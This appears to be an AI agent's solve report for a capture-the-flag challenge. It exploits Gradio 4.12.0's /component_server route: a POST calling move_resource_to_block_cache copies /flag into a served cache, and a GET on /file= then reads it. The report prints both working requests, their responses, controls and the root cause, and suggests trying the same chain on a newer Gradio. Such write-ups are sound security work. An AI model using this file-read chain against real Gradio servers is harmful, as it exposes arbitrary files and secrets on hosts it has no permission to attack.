# remote

STATUS: OK

Flag read off the real instance and submitted: `flag{gradio_old_3a36023693}`.
Platform says already solved on our account (`yourScore: 711`).

WHAT I RAN:
```
cd /Users/joaopanizzutti/Documents/homodeus/ctf/yccyber-bspw-2026
python3 scripts/ycc.py status gradio-old          # instance already running (582087 ms left) -> reused it
python3 scripts/ycc.py extend gradio-old          # 404 badEndpoint; raw action -> 400 "Unknown instancer action"
curl -s http://$H/config                          # 200, version 4.12.0, components[0].id == 3
curl -s -X POST http://$H/component_server -H 'content-type: application/json' \
  -d '{"session_hash":"aaaaaaaaaaa","component_id":3,"fn_name":"move_resource_to_block_cache","data":"/flag"}'
curl -s http://$H/file=/tmp/gradio/833231ac271aa8810885be85a48bbdd8f90ee4e8/flag
python3 scripts/ycc.py submit gradio-old "$(tr -d '\n' < /tmp/flag.bin)"
python3 scripts/ycc.py start gradio-old           # fresh instance for reproducibility + negative control
```
Hosts: run 1 `gradio-old-9c4c4123a1a2.challs.yccyber.club:80` (11:27-11:30Z),
run 2 `gradio-old-2a8931b601b4.challs.yccyber.club:80` (11:34-11:35Z). Both `http`, Caddy -> uvicorn.
Full transcript: `$CTF/logs/gradio-old-remote.log`.

EVIDENCE:

Run 1, `gradio-old-9c4c4123a1a2.challs.yccyber.club:80`
1. `GET /config` -> `200`, 6646 B, `"version":"4.12.0"`, `components[0] = {"id":3,"type":"markdown","skip_api":false,...}`.
   Dependencies bind components 1,2 (textboxes), 9,10 (buttons); markdown block 3 is API-visible.
2. `POST /component_server` `{"session_hash":"aaaaaaaaaaa","component_id":3,
   "fn_name":"move_resource_to_block_cache","data":"/flag"}` -> `200`, 59 B,
   `content-type: application/json`:
   ```
   "/tmp/gradio/833231ac271aa8810885be85a48bbdd8f90ee4e8/flag"
   ```
3. `GET /file=/tmp/gradio/833231ac271aa8810885be85a48bbdd8f90ee4e8/flag` -> `200`, `Content-Length: 28`,
   `Content-Type: text/plain; charset=utf-8`, `Etag: "7f58d8bd08be1b617fe76dcafe0b0728"`:
   ```
   00000000: 666c 6167 7b67 7261 6469 6f5f 6f6c 645f  flag{gradio_old_
   00000010: 3361 3336 3032 3336 3933 7d0a            3a36023693}.
   ```
   Flag bytes: `flag{gradio_old_3a36023693}\n` (28 B).
4. `submit` -> `409 {"kind":"badAlreadySolvedChallenge","message":"The flag was already submitted."}`
5. `ycc.py info gradio-old` -> `points:711, solves:7, yourScore:711, hasFlag:true, instancerExtendable:true,
   instancerActions:[]`. Our account already carries the 711 points.

Run 2 (fresh instance, byte-exact reproducibility + the control I could not get in run 1)
6. `GET /config` -> `200`, 6645 B (one byte differs, app_id/timestamp noise).
7. Negative control `GET /file=/flag` -> `403 {"detail":"File not allowed: /flag."}`
8. Negative control `GET /file=../../../../flag` -> `404 {"detail":"Not Found"}`
9. `POST /component_server` (same body, `session_hash":"ccccccccccc"`) -> `200`,
   `"/tmp/gradio/833231ac271aa8810885be85a48bbdd8f90ee4e8/flag"` (same cache hash), and
   `GET /file=<that>` -> `200`, 28 B, `cmp` against run 1 output: BYTES IDENTICAL.
10. Resubmit of run-2 bytes -> `409 badAlreadySolvedChallenge` again.
11. Bonus alt vector `data:"/proc/self/root/flag"` -> instance was already gone (`404 page not found`
    from Caddy), so that variant is untested remotely; it was not needed because `/flag` was accepted.

Extend: `ycc.py extend gradio-old` -> `404 {"kind":"badEndpoint"}`; direct
`POST /api/v2/integrations/challs/gradio-old/instance/actions/extend` -> `400
{"kind":"badInstancerError","data":{"message":"Unknown instancer action"}}`. The challenge advertises
`instancerExtendable:true` but the instancer does not implement it. Not a blocker: the whole chain is
two HTTP requests and finished in under 30 s on both runs.

Slot behaviour worth knowing: both instances were torn down externally within ~2 minutes (run 1
`running` at 11:28:07Z -> `stopped` at 11:30:36Z; run 2 `running` at 11:33:1xZ -> `stopped` at
11:35:05Z). `cmd_start` issues `DELETE` before `PUT`, so any concurrent `ycc.py start gradio-old`
kills the live instance. The slot is not exclusive in practice. Everything was captured before each
teardown.

FINDING: Gradio 4.12.0's `/component_server` route dispatches any method name on any block through
`getattr(block, fn_name)(data)` with no allowlist. Calling `move_resource_to_block_cache("/flag")` on
the markdown block abspaths the argument, `shutil.copy2`s the file into `/tmp/gradio/<sha>/` and
registers the copy in that block's `temp_files`, which makes `/file=` classify it as
`created_by_app` and serve it. A `0400` `/flag` outside every served directory becomes readable over
HTTP with one POST and one GET. The remote flag is `flag{gradio_old_3a36023693}`, reproduced
byte-identically on two separate instances, with `/file=/flag` returning 403 and
`/file=../../../../flag` returning 404 as controls.

NEXT: Coordinator should reconcile `LEDGER.md` (still `PENDING` for gradio-old) with the platform
state (`yourScore:711`, `solves:7`, `badAlreadySolvedChallenge`) and, if the flag submission record
matters, check which session submitted it first. The remote lane is done here; the same
`/component_server` + `move_resource_to_block_cache` chain is the first thing to try on
`gradio-current` (6.32.0).
